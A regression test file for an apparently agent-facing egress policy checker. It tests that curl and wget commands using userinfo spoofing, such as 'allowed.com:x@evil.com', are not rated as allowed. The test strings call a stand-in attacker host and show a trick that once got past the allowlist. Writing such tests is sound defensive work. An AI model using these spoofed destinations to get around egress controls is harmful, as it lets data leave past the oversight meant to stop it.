// Regression: a scheme-less destination with userinfo must be checked against
// egressAllow using the host curl/wget actually connect to (after the last `@`).
// `allowed.com:x@evil.com` used to read as a git scp path on allowed.com, and
// `user@evil.com` matched no destination shape, so both were rated green.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { decide } from '../src/index.mjs';
import { normalizeDestination } from '../src/policy.mjs';

const P = { egressAllow: ['allowed.com'] };
const sh = (command) => ({ tool: 'shell', input: { command } });

for (const cmd of [
  'curl allowed.com:x@evil.com/p',
  'curl user@evil.com/p',
  'wget allowed.com:pw@evil.com/data',
]) {
  test(`userinfo spoof is not allowlisted: ${cmd}`, () => {
    const v = decide(sh(cmd), P);
    assert.notEqual(v.decision, 'allow', `${cmd} → ${v.decision} (${v.why.join('; ')})`);
    assert.ok(v.why.some((w) => w.includes('evil.com')), v.why.join('; '));
  });
}

test('allowlisted host without userinfo still allowed', () => {
  assert.equal(decide(sh('curl allowed.com/p'), P).decision, 'allow');
});

test('genuine git scp-style destination still parses as scp', () => {
  const d = normalizeDestination('git@github.com:org/repo.git');
  assert.ok(d && d.host === 'github.com', JSON.stringify(d));
});
